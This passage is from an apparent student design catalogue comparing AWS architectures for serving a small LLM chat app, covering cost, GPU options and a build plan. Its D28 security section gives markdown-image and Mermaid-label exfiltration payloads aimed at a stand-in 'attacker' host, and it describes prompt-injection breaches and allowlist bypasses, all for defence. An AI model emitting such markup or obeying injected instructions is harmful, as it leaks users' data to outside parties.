> degradation without adding a single AWS service. ❌ **But "no new failure mode" is wrong, and
> the review caught it** — it adds at least three on a 4 vCPU / 8 GiB task:
> **(1) RAM.** Peak RSS ≈ **2x** the GGUF, so 2B+0.8B ≈ 3.1 GB — and `--cache-ram` **defaults to
> 8192 MiB**, so two servers each claiming an 8 GiB prompt cache on an 8 GiB task is an OOM kill.
> ⚠ On ARM, llama.cpp issue #19578 reports repack under `--mmap` **doubling** RAM again.
> **(2) Threads.** Decode peaks at ~2 threads on 4 cores; two servers each sized for the box
> oversubscribe it, and nobody has sized the `-t` split.
> **(3) The quoted lane speeds are single-slot figures relabelled as 2-slot figures**, and they
> additionally assume the other model is idle — which is not the condition the downshift exists
> for. See `../05_what-to-build.md` §3d for the recommendation to replace this with **X9's
> brevity lane**.

**UI:** model picker, plus *"switched to fast model — high load"*. Both are honest and both demo well.

---

## D24 · All-serverless, end to end

```mermaid
flowchart LR
  C[Client] --> CF["CloudFront + S3<br/>the SPA"]
  C --> LW["Lambda <b>Web Function</b><br/>gateway · streaming"]
  LW --> DDB[("DynamoDB<br/>quota · conversations")]
  LW --> LG["Lambda <b>GPU Event Function</b><br/>vLLM · g6f"]
  X["⚠ Event Functions only:<br/>can the token stream<br/>cross this boundary?"]:::warn -.-> LG
  classDef warn fill:#5a1e1e,color:#fff
```

Now buildable in principle, because of the 18 Nov Lambda GPU release. **Scale to zero everywhere,
no ALB, no NAT, no idle cost at all.**

> ⚠ **It hinges on one unanswered question:** GPU is documented for **Event Functions**, and the
> streaming gateway would be a **Web Function**. If tokens cannot stream across that boundary, this
> collapses into D6 — spinner, then a wall of text.

> ### ❌ And the gateway half is now dead anyway
> **"Lambda function URLs do not support response streaming within a VPC environment."** Our
> inference task is in a VPC. **A streaming Function URL gateway cannot reach it privately.**
> On top of that, **Lambda response streaming is a Node.js managed-runtime feature** — Python
> needs a custom runtime or the Lambda Web Adapter, which is exactly the kind of exotic choice
> that costs marks on a stack graded for resembling the class's.
> And one cost trap: *"Streamed responses are not interrupted when the invoking client connection
> is broken. Customers are billed for the full function duration."* **A user closing the tab
> bills to completion.** (`research/ingress-and-streaming.md` §4)

**Also:** it is the furthest thing from the `stack.py` being graded, and it needs the G-instance
quota raised first.

> **Reject for 17 December, present as "the design that became possible three weeks ago."** That
> is a genuinely good closing slide: *the architecture we would choose if this course ran next
> semester.*

**UI:** full if streaming works, broken if not. The whole design rests on it.

---

## D25 · Local-first with hosted-API failover *(availability, not capacity)*

```mermaid
flowchart LR
  GW["gateway"] --> H{"health"}
  H -->|"local healthy"| L["llama-server"]
  H -->|"local down"| API["hosted API"]
  H -->|"both down"| E["cached / 503"]
```

D21's mechanism aimed at a different failure: **the inference task dying mid-demo.** One
`cdk deploy` away from D21 — same Strategy, different trigger.

> **Worth 30 seconds in the presentation as the disaster-recovery answer**, and worth actually
> wiring if the overflow path exists anyway. *"Our inference tier can die on stage and the demo
> keeps working"* is a strong thing to be able to say.

**UI:** a degraded-mode banner.

---

## Master comparison

**UI ceiling** = the best chat experience the design can support. **Three-property check** =
scale-to-zero / GPU / streaming, the table in Part 6.

### The container designs

| | Design | Cost | Perf | Scale | Security | UI ceiling | Artillery-safe | Grading risk |
|---|---|---|---|---|---|---|---|---|
| **D1** | Monolith CPU | **best** ($0.132) | **best** | poor | poor | stateless chat only | ✅ | medium |
| **D2** | Two-tier CPU *(class stack)* | good | good | good | good | stateless chat only | ✅ | **none** |
| **D3** | **D2 + admission + cache + tail + UI** | good ($0.138) | **best** | **best** | good | **full** | ✅ | **very low** |
| **D4** | + API Gateway / Cognito | good | good | good | **best** | full, **if streaming survives** | ⚠ verify | low-med |
| **D5** | + CloudFront edge | good | good | good | better | full, **if SSE survives** | ⚠ SSE risk | medium |
| **D13** | ECS on EC2 | good sustained | good | manual | good | no difference | ✅ | high |
| **D14** | Semantic layer / OpenSearch | poor | embed on hot path | good | good | needs a "similar" badge | ✅ | medium (RAG = trap) |

### The stream-breakers — rejected for the same reason, three times

| | Design | Why it dies |
|---|---|---|
| **D6** | Event-driven async | no token stream |
| **D8** | Dataflow Kinesis | no token stream + per-shard head-of-line blocking |
| **D17** | **SageMaker Async** | **GPU ✅, scale-to-zero ✅, streaming ❌.** S3 in, S3 out |

### The GPU and serverless substrates

| | Design | zero | GPU | stream | Verdict |
|---|---|---|---|---|---|
| **D7** | Lambda CPU | ✅ | ❌ | ✅ | cold start lands on TTFT |
| **D9** | Bedrock / SageMaker, **their** model | ✅ | ✅ | ✅ | no slots to show — the course's subject disappears |
| **D10** | **GPU + vLLM on EC2** | ❌ | ✅ | ✅ | the benchmark slide. ⚠ *The "$0.11 vs $4.90 per 1M" pairing compares each platform at **its own** utilisation; at our actual 11 tok/s the **CPU is 4x cheaper** — see the correction in `03_the-unit-argument.md`. The GPU throughput input is also the shakiest number in the folder (`02_cost-model.md`)* |
| **D11** | Modal / RunPod / Beam | ✅ | ✅ | ✅ | **off AWS** — 1.8-4.2 s reported cold start |
| **D15** | **Lambda Managed Instances GPU** | ✅ | ✅ | **❌ settled — no** | **Disqualified for chat.** Event Functions only, so responses return whole and TTFT is unobservable. Still the best *"we checked AWS's newest release and it does not fit"* slide |
| **D16** | SageMaker Serverless | ⚠ | ❌ | ✅ | no GPU, ~6 GB cap |
| **D18** | SageMaker Real-time + IC | ⚠ 1 source | ✅ | ✅ | closest to all three; not the class stack |
| **D19** | **Bedrock Custom Model Import** | ✅ | ✅ | ✅ | **our weights, no infra** — but **~1 min cold start** |
| **D20** | EKS + Karpenter | ✅ | ✅ | ✅ | right at 100x our load, wrong here |

### The hybrids — one Strategy, five second tiers

| | Second tier | Idle cost of tier 2 | Helps in a 15-min test? | Verdict |
|---|---|---|---|---|
| **D12** | tiered multi-model + overflow | — | ✅ | the umbrella design |
| **D21** | **Bedrock on-demand** | **zero** | ✅ | strong, but **"is that still our model?"** |
| **D22** | GPU burst | high | ❌ cold start > test | the scale-for-real answer |
| **D23** | **a second, smaller local model** | **the RAM — ⚠ more than budgeted** | ✅ | 🔴 **decision open.** Adds OOM, thread-contention and ARM-repack risk on 8 GiB. **X9's brevity lane** (`11_combinations.md` §5) gets the same effect with none of it |
| **D24** | all-serverless, Lambda GPU | zero | **❌ no — settled** | the closing slide, not a design |
| **D25** | hosted-API failover | zero | ✅ availability | 30 seconds of insurance |

> **The pattern across all 25:** the rejections cluster into **three causes**, not twenty-five.
> **No streaming** (D6, D8, D17), **nothing of ours left to show** (D9, D16, D18), and **not the
> stack being graded** (D13, D20, D24). Say that out loud and twenty-five designs become one
> slide.

---

## The plan — **one system, submitted and presented**

> **Correction to the earlier version of this file.** It had SUBMIT D3 / PRESENT D12 / PROVE D10.
> **That was wrong: what gets submitted is what gets presented.** There is one deployed system.
> Everything else is either *measured evidence about* it or *a slide about what we rejected.*

```mermaid
flowchart TD
  B["<b>THE SYSTEM</b> — deployed, demoed, submitted<br/>D3 + D23"] --> B1["two-tier Fargate CPU, llama.cpp"]
  B --> B2["token-bucket limiter · bounded queue · output budget"]
  B --> B3["exact cache · event tail · our SPA from the gateway"]
  B --> B4["<b>two models, Strategy router</b><br/>downshift to 1B under load"]
  B --> E["<b>EVIDENCE</b> — measured, not deployed"]
  E --> E1["15-min g6 + vLLM run, ~$0.22<br/>$0.11 vs $4.90 / 1M tokens"]
  E --> E2["llama-bench: 1B vs 2B, x86 vs Graviton"]
  E --> E3["abort-frees-slot test · cold-start paths"]
  B --> S["<b>SLIDES</b> — rejected, with reasons"]
  S --> S1["no streaming: D6 · D8 · D17"]
  S --> S2["nothing of ours to show: D9 · D16 · D18"]
  S --> S3["not the graded stack: D13 · D20 · D24"]
  S --> S4["<b>the three-property table</b><br/>zero · GPU · stream, pick two"]
  style B fill:#1e3a5f,color:#fff
  style E fill:#5a2d5a,color:#fff
  style S fill:#2d4a22,color:#fff
```

### Why D3 + D23 is the right single answer

**It is the only design that is simultaneously safe to deploy and interesting to present**, which
is now a hard requirement rather than a preference.

| Requirement | How it is met |
|---|---|
| `stack.py` graded on **commonalities with the class stack** | D3 *is* the class stack plus knobs in the same `DEFAULTS` style |
| **50% peer vote** — it has to look good | the UI shows queue position, a live slot meter, a model picker and a cached badge. **The thesis is on screen while the load test runs** |
| **50% TA** — Artillery at saturation | admission control, 429 with `Retry-After` instead of 60-second 504s |
| professor's *don't over-build* warning | **D23 adds no AWS service** — but ❌ *not* "no new failure mode": it adds RAM, thread-contention and OOM risk on an 8 GiB task (see D23 above). **X9's brevity lane gets the same effect with none of it** |
| the course's own subject | slots, Little's Law, the connection pool. **Nothing is delegated to a managed service that would hide it** |

**D23 over D21 (Bedrock overflow)** for the submitted system: D21 is the better production answer
and the more impressive demo, but it raises *"are you still serving your own model?"* and puts a
metered external bill inside an Artillery run. **D23 gets the same graceful-degradation story
entirely on our own infrastructure.** Wire D21 only if the TA says overflow is acceptable — the
question is below.

### What is measured but not deployed

Both are evidence *about* the submitted system, so they do not violate submit = present:

1. 🔴 **The 15-minute g6.xlarge + vLLM run, ~$0.22.** Produces our own $/token number instead of a
   quoted one, and answers *"why not a GPU?"* with a measurement. ⚠ *Reviewer recommends cutting:
   the cost is not the $0.22, it is the **quota approval with unknown lead time**. Falling back to
   cited L4 figures keeps the slide, and "we did not run it because the quota was a deadline risk
   we chose not to take" is itself a competent engineering answer.*
2. **`llama-bench` across 1B / 2B, x86 / Graviton.** Decides D23's two models on data.

### The order to build in

| | | Stop here and it is still a complete submission |
|---|---|---|
| 1 | three stages working: native → docker → `cdk deploy` | ❌ not yet |
| 2 | limiter · bounded queue · output budget | ✅ **this is the pass mark** |
| 3 | the UI, groups 1 and 2 (`05_what-to-build.md` §2d) | ✅ **and now it demos well** |
| 4 | exact cache + event tail | ✅ |
| 5 | 🔴 **D23 second model + Strategy router** — *or* **X9's brevity lane**, decision open | ✅ **and now it is distinctive** |
| 6 | 🔴 the GPU benchmark run — *reviewer recommends cutting it*: the G-instance quota defaults to 0 vCPUs with unknown approval time | evidence, not code |

**Each row is independently shippable.** If Thursday goes badly, we stop at 3 and still present a
coherent system.

---

## Open — what the plan is waiting on

**The plan above is the default.** Two of the questions below are now **settled from primary
sources** and struck through; they are kept so the reasoning survives. **None of the rest blocks
building the must-haves in `05_what-to-build.md`** — and the seven *internal* decisions, the ones
that need no one's answer but ours, are in **`05_what-to-build.md` §3e**.

| Question | Who | If the answer is... | Then |
|---|---|---|---|
| **Is the inference engine ours too, or is llama.cpp fixed?** Drafted in `04_decisions.md` §6 | TA | *ours* | nothing changes — llama.cpp still wins on CPU. Only the **D10 bonus run** gets easier to justify |
| | | *fixed* | nothing changes. The question exists to rule out a hidden requirement |
| ~~**Does Fargate actually support GPU?**~~ **✅ SETTLED from AWS docs — it does not.** `gpu` is listed verbatim among the task-definition parameters *"not valid in Fargate tasks"*, and the ECS GPU page ties GPU to container instances, never Fargate | — | — | ⚠ **But the professor said *"Fargate GPU is allowed"*** (`01_the-brief.md`). **Ask him before the talk.** Telling a room — half of whom vote on you — that the announcement was wrong, without having checked, is a presentation risk the folder had been treating as a win. Asking first costs nothing and turns it into a shared finding |
| **Is there a required UI spec** — framework, features, or free choice? | TA | *free choice* | `09_the-ui.md` §4-5 as written |
| | | *specified* | re-scope group 3 of the UI feature list |
| **Will `load-test.yml` be released before 17 Dec?** | professor | *yes* | tune admission thresholds against the real load shape instead of guessing |
| **Is overflow to a hosted model acceptable**, clearly labelled and reported separately — or does everything have to be served by us? (**D21**) | TA | *acceptable* | wire D21 on top of D23. Best demo in the deck |
| | | *not acceptable* | **D23 only** — which is the current plan anyway |
| ~~**Can a Lambda GPU function stream tokens over HTTP?**~~ **✅ ANSWERED 2026-12-09 — no.** AWS docs, verbatim: *"Lambda Managed Instances currently support only Lambda Event Functions."* There is no Web Function shape on the GPU path, so responses return whole and **TTFT is not even an observable quantity through a Lambda invoke**. **D24 is the closing slide, not a design** (**D15**, **D24**) | — | — | — |

> **Nothing here changes D3 as the submission.** Every open question affects what we *present*
> or how hard we push the bonus, not what we build. Start building.

---

## Where the old names went

The research files use the earlier A-G / H-M / Hybrid / P1-P6 labels. **This catalogue is the only
list of designs**; the table below is the decoder so nothing in `research/` reads as orphaned.

| Old label | Source file | Now |
|---|---|---|
| A — Monolith | topologies | **D1** |
| B — Two-tier | topologies | **D2** |
| C — Serverless Lambda | topologies | **D7** |
| D — SageMaker | topologies | **D9** |
| E — Event-driven SQS | topologies | **D6** |
| F — Dataflow Kinesis | topologies | **D8** |
| G — Hybrid *(recommended)* | topologies | **D3** |
| H — CloudFront edge | class-weeks | **D5** |
| I — API Gateway + Cognito | class-weeks | **D4** |
| J — Response cache | class-weeks | folded into **D3** |
| K — Semantic layer | class-weeks | **D14** |
| M — EC2 instead of Fargate | class-weeks | **D13** |
| Hybrid 1 "minimal and safe" | class-weeks | **D2** |
| Hybrid 2 "cache-first" | class-weeks | **D3** |
| Hybrid 3 "gated" | class-weeks | **D4** |
| Hybrid 4 "everything" | class-weeks | **D12** |
| P1 — low-load internal | production | **D1 / D2** |
| P2 — production default | production | **D10** |
| P3 — spiky, scale-to-zero | production | **D11** |
| P4 — hybrid tiered | production | **D12** |
| P5 — fully managed | production | **D9** |
| P6 — everything | production | **D12** + roadmap |

**Nothing from the sweeps is missing.** D13 and D14 were the only two that had no home here;
they do now.

---

# Part 8 — Open tracks (D26+) · *added 2026-12-09, research in flight*

> **Why this part exists.** The constraint note at the top of this file changed what is reachable.
> Four research tracks are running against primary sources; this part holds the designs they
> affect. **Everything here is provisional and marked so.** Nothing in Parts 1–7 has been deleted
> or demoted — this is additive, as the exploration mandate requires.

| Track | Question | Status |
|---|---|---|
| **T1 · Fractional GPU** | Is `g6f` (1/8, 1/4, 1/2 of an L4) real, and does a 1/8 slice get 1/8 of the *memory bandwidth*? | 🔬 **running** |
| **T2 · Agent features** | Tool calling on small models, web search, file upload as context, streaming-markdown rendering | 🔬 **running** |
| **T3 · Bigger model** | What is actually best at 3–4B / 7–9B / 12–16B, and does MoE help on CPU? | 🔬 **running** |
| **T4 · Security** | Prompt injection via search and uploads, untrusted file parsing, SSRF, WAF, auth | 🔬 **running** |

---

## D26 · Fractional GPU — **the finding that reopens everything**

```mermaid
flowchart LR
    CL["Artillery / client"] --> ALB["public ALB :80"]
    ALB --> GW["Gateway · Fargate 0.5 vCPU<br/>admission control + SSE relay"]
    GW --> IALB["internal ALB :8080"]
    IALB --> INF["<b>ECS on EC2 · g6f.xlarge</b><br/>1/8 L4 = 3 GB VRAM<br/>llama-server CUDA, N slots"]
    MF["ModelFetcher<br/>init container"] -.->|"S3 → /models"| INF
    style INF fill:#5f1e3a,color:#fff
    style GW fill:#1e3a5f,color:#fff
```

**Identical in shape to D3.** Only the inference box changes — same gateway, same admission
control, same queue, same UI. **That is the point: the CPU/GPU choice is a swap on axis 1, not a
different system.** It is also why both can be built and compared, which is a far better result
than picking one.

### The arithmetic that makes this interesting

> ### ⚠️ Corrected 2026-12-09 — every GPU multiplier previously here was understated by 25%
> The old table compared g6f against **$0.1975/hr, which is the x86 Fargate rate.** Our design is
> **Graviton/ARM64** (M2 in `11_combinations.md`, and the $0.138 D3 headline in `02_cost-model.md`
> is *already* the ARM figure). AWS prices Fargate ARM **20% lower**, so the honest baseline is
> **$0.1580/hr**. Both columns are given below; the ARM one is the one that matches our design.

| | $/hr | vs x86 $0.1975 | **vs ARM $0.1580** | per 30-min demo | model that fits |
|---|---|---|---|---|---|
| **Fargate 4 vCPU, x86** | $0.1975 | 1.00× | 1.25× | $0.099 | 2B |
| ⭐ **Fargate 4 vCPU, ARM64** *(baseline, D3)* | **$0.1580** | 0.80× | **1.00×** | **$0.079** | 2B |
| **g6f.large** — 2 vCPU/8 GiB, 1/8 L4, 3 GB | $0.2020 | 1.02× | **1.28×** | $0.101 | ~3–4B |
| **g6f.xlarge** — 4 vCPU/16 GiB, 1/8 L4, 3 GB | **$0.2375** | 1.20× | **1.50×** | **$0.119** | ~3–4B |
| **g6f.2xlarge** — 8 vCPU/32 GiB, 1/4 L4, 6 GB | $0.4750 | 2.41× | **3.01×** | $0.237 | ~7–8B |
| **g6f.4xlarge** — 16 vCPU/64 GiB, 1/2 L4, 12 GB | $0.9500 | 4.81× | **6.01×** | $0.475 | ~14–16B |
| g6.xlarge — full L4, 24 GB *(= D10)* | $0.8048 | 4.08× | **5.09×** | $0.402 | ~32B |

Against what CPU does to the same models:

| | single stream | **per user at 4 concurrent** |
|---|---|---|
| 2B on 4 vCPU CPU | ~11 tok/s | **4.8** — marginal (reading speed ≈ 5) |
| 4B on 4 vCPU CPU | ~5.6 | **2.4** — half reading speed |
| 8B on 4 vCPU CPU | ~3.0 | **1.3** — unusable |
| 2B on one L4 *(MEASURED)* | ~73 | **31 at _64_ concurrent** |
| 8B on one L4 *(MEASURED, A10 proxy)* | ~30 | ~22 at 64 |

> **The conclusion this points at:** on CPU, a bigger model is the one change that makes *every*
> goal worse simultaneously — same cost, half the speed, fewer concurrent users, worse demo. On a
> fractional GPU it does not. **A 7B on a quarter of an L4 costs 14 cents more per demo.**

### ✅ RESOLVED 2026-12-09 — and the answer argues *against* g6f for this demo

**1. The bandwidth question is answered, and it is not 1/8.** NVIDIA vGPU on L4 uses **time-slicing**
(not MIG — Ada has no MIG; not MPS). A slice gets **100% of the ~300 GB/s while it is scheduled and
0% while it is not.** Average bandwidth = (share of wall clock) × 300 GB/s. Measured proxy (Colfax,
A30): a *lone* time-sliced vGPU reaches **786 GB/s of a 933 GB/s card — 84%**; under 4-way load it
collapses to **160 GB/s (~1/N)** with an ~18% context-switch tax.

> ### 🚨 2. But the real blocker is that AWS does not publish **which vGPU scheduler** they configure.
> Three exist: **best effort** (default; a lone slice can exceed its share) → **~73 tok/s**;
> **equal share** (1/N of *running* slices); **fixed share** (hard cap even when the rest of the card
> is idle) → **~9 tok/s, below our 11 tok/s CPU baseline, at 1.5× the price.**
> **That is an 8× spread riding on an undocumented setting.** With a 2 ms time slice against a
> ~13.7 ms decode step, a slice is preempted ~7 times per token.

**3. CUDA profiling is disabled on vGPU.** The CUPTI Event/Metric APIs are unsupported (NVIDIA bug
4041169). **For a capstone premised on *measured* capacity engineering, that is near-disqualifying** —
we could not produce the evidence the report is graded on.

**4. It forces ECS on EC2 (D13)** — Fargate has no GPU, settled. GPU AMI, capacity provider, driver
matching, and a CUDA image that is multi-GB rather than 307 MB, so the cold-start arithmetic in
`10_cold-start.md` §1 does **not** transfer.

> ### 📌 Quota — request both codes now regardless of the decision. It is free and removes a deadline risk.
> ⚠️ **There are TWO separate buckets, and the most common self-inflicted failure is raising one and
> then launching the other.** The unit is **vCPUs, not instances**, and **AWS publishes no approval SLA.**
> ```
> aws service-quotas request-service-quota-increase --service-code ec2 --quota-code L-DB2E81BA --desired-value 8 --region us-east-1
> aws service-quotas request-service-quota-increase --service-code ec2 --quota-code L-3819A6DF --desired-value 8 --region us-east-1
> ```
> `L-DB2E81BA` = Running On-Demand G and VT instances (default **0**).
> `L-3819A6DF` = All G and VT **Spot** Instance Requests (default **0**).

> ### ⭐ What replaced D26 as the answer to "a bigger model"
> **MoE plus RAM, not a bigger dense model, and not a GPU.** Fargate allows **8–30 GiB at 4 vCPU**,
> memory is billed separately and cheaply, and llama.cpp's CPU MoE path is a **true sparse gather**
> (8.3× measured over a dense model at the same footprint). **Going from 8 GiB to 24 GiB costs 2.8
> cents more per demo** and unlocks a **35B-total / 3B-active** model at ~8.6 tok/s against the 2B's
> 11. Full analysis: **`research/model-survey.md`**. Fractional-GPU detail: **`research/fractional-gpu.md`**.
>
> **Second, independent reason our engine choice was right:** vLLM reserves **18,228 MiB** and SGLang
> **18,345 MiB** for the *same 2B model* by default — **neither fits any g6f size.** llama.cpp's
> **2,930 MiB** is the only one in the ballpark.

**UI:** identical to D3 — nothing about the UI changes. **Cost:** see table. **Grading risk:**
*was* "high" on the old weighting; **re-scoring pending the constraint change.**

---

## D27 · The agentic layer — tools, web search, file upload

```mermaid
flowchart TD
    UI["Chat UI<br/>streamed markdown + Mermaid"] --> GW["Gateway"]
    GW --> AC["Admission control<br/>bounded slots + 429"]
    AC --> ORCH["<b>Tool orchestrator</b><br/>parse tool_calls → dispatch → re-prompt"]
    ORCH <-->|"OpenAI-compatible<br/>/v1/chat/completions<br/>with tools[]"| INF["llama-server<br/>--jinja, GBNF-constrained"]
    ORCH --> T1["web_search<br/>→ external API"]
    ORCH --> T2["read_document<br/>→ chunk store"]
    ORCH --> T3["write_file<br/>→ S3 presigned"]
    UP["File upload"] --> PARSE["Parser<br/><i>isolated</i>"] --> T2
    style ORCH fill:#1e3a5f,color:#fff
    style PARSE fill:#5f3a1e,color:#fff
```

**What this costs in the only currency that is scarce — prefill tokens:**

| Feature | Inference cost | Why |
|---|---|---|
| markdown / Mermaid / syntax highlighting | **zero** | pure client-side render |
| file *generation* (download .md/.csv) | **zero** | the model was emitting the text anyway |
| web search | **small but real** | tool schemas sit in *every* prompt; results re-enter as prompt tokens |
| **file upload as context** | **🚨 high** | **prefill is compute-bound, and a long prompt stalls every other user's stream.** This is head-of-line blocking — the one feature that can visibly damage the load-test numbers |

> **The architecture argument worth making on a slide:** *a 2B with live web results beats an 8B
> without them.* If that holds, features differentiate more cheaply than parameters do — and it
> is what actual deployed agents do. **It also means T2 and T3 are competing answers to the same
> question**, which is exactly the kind of trade-off this project is graded on.

### ✅ RESOLVED 2026-12-09 — every open question answered, three with our own measurements

| Question | Answer |
|---|---|
| Does tool calling work **with streaming**? | ✅ **Yes.** `common_chat_msg_diff::compute_diffs()` emits `delta["tool_calls"]` in SSE chunks. **The widely-cited May-2025 "streaming doesn't work with tools" claim is obsolete** |
| Token overhead of a 3-tool schema | **491 tokens — MEASURED** against the real Qwen3.5 template. ~201 fixed boilerplate + 79–106/tool. **24% of a 2048-token slot** |
| Naive injection or chunk-and-retrieve? | **Neither crosses over — a slot holds 1.1 pages.** A PDF page is **1,013 Qwen tokens (MEASURED, 3 real papers)**. RAG wins from page two |
| Smallest model that calls tools reliably | Qwen3.5-2B ships a **dedicated llama.cpp handler by name** (`qwen3_coder`), with an explicit small-model workaround: arguments accepted **in any order** *"as Qwen does not always adhere to the order provided"* |

> ### ⭐ Trimming the tool schemas is the wrong fix — the prefix is **cacheable**.
> `--cache-prompt` and `-sps 0.10` are **both on by default**, so the tool block is paid **once per
> slot, then ~0**. 🚨 **But one timestamp or user-ID above the tools destroys it for every token
> after.** Put retrieved chunks and search results at the **end** of the prompt, never the top —
> and put `cache_n/(cache_n+prompt_n)` from the response `timings` on the dashboard as free evidence.

> ### 🚨 Two things that will distort the Artillery numbers if not handled
> **1. `-b 256`.** llama.cpp mixes prefill chunks and decode tokens in the *same* forward pass, so at
> the default `-b 2048` **one 2-page upload takes every other user's inter-token gap from 0.21 s to
> ~20.9 s — a 101× tail blow-up.** `-b 256` cuts the worst stall to 2.8 s. **The single
> highest-value one-line change in the project**, and the trade (p99 TTFT vs prefill throughput) is
> exactly the kind of defended decision the course grades.
> *(Correction: the knob is `-b`, logical batch — **not** `-ub`, which only splits the kernel.)*
>
> **2. Tool calling turns one request into two or more**, so the sustainable arrival rate drops
> **~30%** (≈59 s/turn vs 41.6 s). **Expose two endpoints and tell the TAs which is which**, or the
> tool path will read as a bug.

🚨 **Also: `llama-server` now ships `--tools read_file,write_file,exec_shell_command,…` and an MCP
stdio client.** The README says *"do not enable in untrusted environments"* and *"the child process
runs with the same privileges as the server."* **Enabling that on an ALB-reachable task is RCE.**
Naming the feature and saying we deliberately did not enable it is free marks.

**Full analysis:** `research/file-upload-and-features.md` and `research/agent-tooling.md`.

---

## D28 · The rich UI — streamed markdown, Mermaid, files

Not a backend design, but it changes what the backend must guarantee, so it belongs on axis 5.

| Requirement | What it forces on the backend |
|---|---|
| **markdown rendered as it streams** | nothing may buffer the SSE — already a D3 constraint, now load-bearing |
| **Mermaid diagrams the model emits** | needs a *validate-then-render* step; the model will emit invalid Mermaid and the UI must not blank out |
| **GIFs / images** | 🚨 **this is an exfiltration channel.** An injected instruction that makes the model emit `![](https://attacker/?data=…)` leaks on render. CSP `img-src` and an allowlist, not auto-rendering remote URLs |
| **file download** | presigned S3 PUT/GET, short TTL |
| **regenerate / edit-and-resend** | a conversation store — the thing D1 cannot do |

### 🚨 RESOLVED 2026-12-09 — and the finding is stronger than expected

> ### The markdown renderer is the **highest-risk feature in the whole project** — above file upload, above web search.
> **19 distinct shipped products** have been breached through exactly the `![](https://attacker/?d=…)`
> channel. The through-line is what makes it a great slide: **in every case the vendor's fix was a
> domain allowlist, and in every case the allowlist was then bypassed** — an expired domain still in
> the CSP (Salesforce), an open redirect on an allowlisted host (EchoLeak/Teams, ChatGPT/Bing), the
> vendor's own image proxy (GitHub Camo, CVSS 9.6), or a default-allowlisted domain (Antigravity).
>
> **The only fix that held was GitHub's: stop rendering remote images.** That is also what
> **OWASP LLM10:2026** now recommends verbatim. ⭐ **~30 minutes of work defeats the entire class.**

> ### ⚠️ Mermaid is a SECOND, independent exfiltration channel — and `securityLevel:'strict'` does not close it
> **Measured in real Chrome, mermaid 12.4.1, default config, no directive at all:** a node label
> `A["<img src='https://attacker/x.png?d=SECRET'>"]` renders a **live remote `<img>`** inside a
> `foreignObject`. **Blocking remote images in the markdown pipeline does nothing here.**
> `strict` blocks script *execution* — it does **not** block remote resource *loads*.
>
> ❌ **Correction:** an earlier note here called **CVE-2026-23630** a Mermaid CVE. **It is not** — it
> is **Docmost** (0.3.0–0.23.2, fixed 0.24.0), and the real defect was **Docmost injecting Mermaid's
> output unsanitised.** On mermaid 12.4.1 `securityLevel` **cannot** be overridden from inside a
> diagram (it is in mermaid's `secure` key list). **`htmlLabels` can be** — including via **YAML
> front matter**. *That* is the hole. **CVE-2025-54881 is real** (fixed 11.10.0 / 10.9.4).
>
> ❌ **And "strip `%%{init}%%` from model output" is the wrong fix.** Mermaid's own directive regex
> is case-insensitive, allows internal whitespace, allows multiline bodies, makes the closing `}%%`
> **optional**, and is unanchored — and it misses YAML front matter entirely.
>
> ✅ **The fix is one config line:** `htmlLabels:false` **plus** `secure:['securityLevel','htmlLabels','secure']`,
> then **sanitise the rendered SVG before inserting it.** Gate on
> `await mermaid.parse(text, {suppressErrors: true})` — it is **async**, and on success it returns
> `{diagramType, config}` where a non-empty `config` means **the diagram tried to set config**, which
> is a free injection detector.
>
> 📌 **Pin `"12.4.1"` exactly, not `^12.4.1`** — the caret carries you into a future 12.x with a new
> DoS. 12.4.1's *sole* change is *"prevent state, flowchart, ER and class diagrams from hanging when
> a container is nested inside itself"* — **a hang on malformed input, which is exactly what a 2B
> emits by accident.** Being on 12.2.0+ also clears a transitive **KaTeX prototype-pollution CVE**
> that 11.x does not.
>
> ⚠️ **Put the timeout around `parse()`, not just `render()`** — `parse()` runs the full
> `Diagram.fromText()`, so it is **where the three 2026 infinite-loop DoS CVEs would fire**, not a
> shield against them.
>
> ❌ **Do not use `securityLevel:'sandbox'`** — it is **being removed in mermaid v13**, and it carries
> five multi-year-open defects. ⭐ **And do not hand-roll a directive stripper: import mermaid's own**
> (`removeDirectives`, `matchFrontMatter`, `stripAnyComments`) — mermaid's source documents that its
> *own* regexes **backtrack quadratically (256–339 ms)**, which is why it ships linear-time scanners.
> **A hand-written regex stripper over untrusted LLM text inherits that ReDoS.**
>
> 🚨 **Never bundle Mermaid.** The UMD build is **1.66 MB gzip on its own** — it would blow the ~1 MB
> budget by itself. `await import()` it on the first diagram. It is still the **highest peer-vote
> return of any feature**: asking the model to draw the architecture live, in a systems-design class,
> is the moment people remember.

> ### 🚨 The finding that no final-output test can ever catch
> **Measured.** For the document ``Example: `<img src="https://attacker/?d=SECRET">` renders an image.``
> exactly **one** stream prefix — the instant the `>` of the tag arrives but **before the closing
> backtick does** — makes `marked` + DOMPurify emit a **live remote `<img>` that fires the request.**
> The *finished* document renders it inertly inside `<code>`. **DOMPurify does not stop this** — a
> remote `<img>` is legal. **`remend` reduces it to zero prefixes.**
>
> This is the concrete answer to "can sanitising a partial document differ from the complete one":
> **yes**, and it means `remend` belongs in the **security** story, not the polish story.

> ### ⚡ And the performance premise everyone repeats is false at our scale
> A full re-parse + re-sanitise + re-insert of a ~960-token answer costs **1.3 ms**; the entire 30 s
> stream is **97 ms** of main-thread time across 147 re-renders. **The reason not to do
> `innerHTML = marked(full)` is DOM *identity*** — it kills text selection, scroll anchoring and
> animations — **not CPU.** So the fix is a **DOM morph** (`morphdom`, 3.1 KB gzip, zero deps), not an
> incremental parser. That kills the main argument for `streaming-markdown` (which is also 19 months stale).
>
> **The whole safe stack is 57 KB gzip:** `marked` + `remend` + DOMPurify + highlight.js (8 langs).

**Correct citations (the numbering changed):** `LLM01:2026` Prompt Injection · `LLM06:2026`
Unbounded Consumption *(was LLM10:2025)* · `LLM10:2026` Improper Output Handling *(was LLM05:2025)*.
Plus the separate **OWASP Top 10 for Agentic Applications (ASI01–ASI10)**, more relevant to the
web-search tool. Full analysis: **`research/security-threats.md`** and **`research/ui-rendering.md`**.

---

## D29+ — reserved

Filled as T1–T4 land. Expected: a GPU-cold-start design, a MoE-on-CPU variant if T3 finds the
sparse path works, a quarantined-LLM / dual-model pattern if T4 finds it is the real answer to
indirect injection, and a self-hosted-search variant if T2 finds SearXNG is cheap enough.

---

## Sources for Parts 6 and 7

**Primary (AWS), fetched 2026-12-09 — these are the ones to trust:**

- [AWS: Lambda adds GPU support on Managed Instances, 18 Nov 2026](https://aws.amazon.com/about-aws/whats-new/2026/11/aws-lambda-gpu-managed-instances/)
- [AWS developer guide: Run GPU-accelerated Event Functions on Lambda Managed Instances](https://docs.aws.amazon.com/lambda/latest/dg/lambda-managed-instances-gpu.html) — instance list, limits table, pricing, scale-to-zero, the quota warning
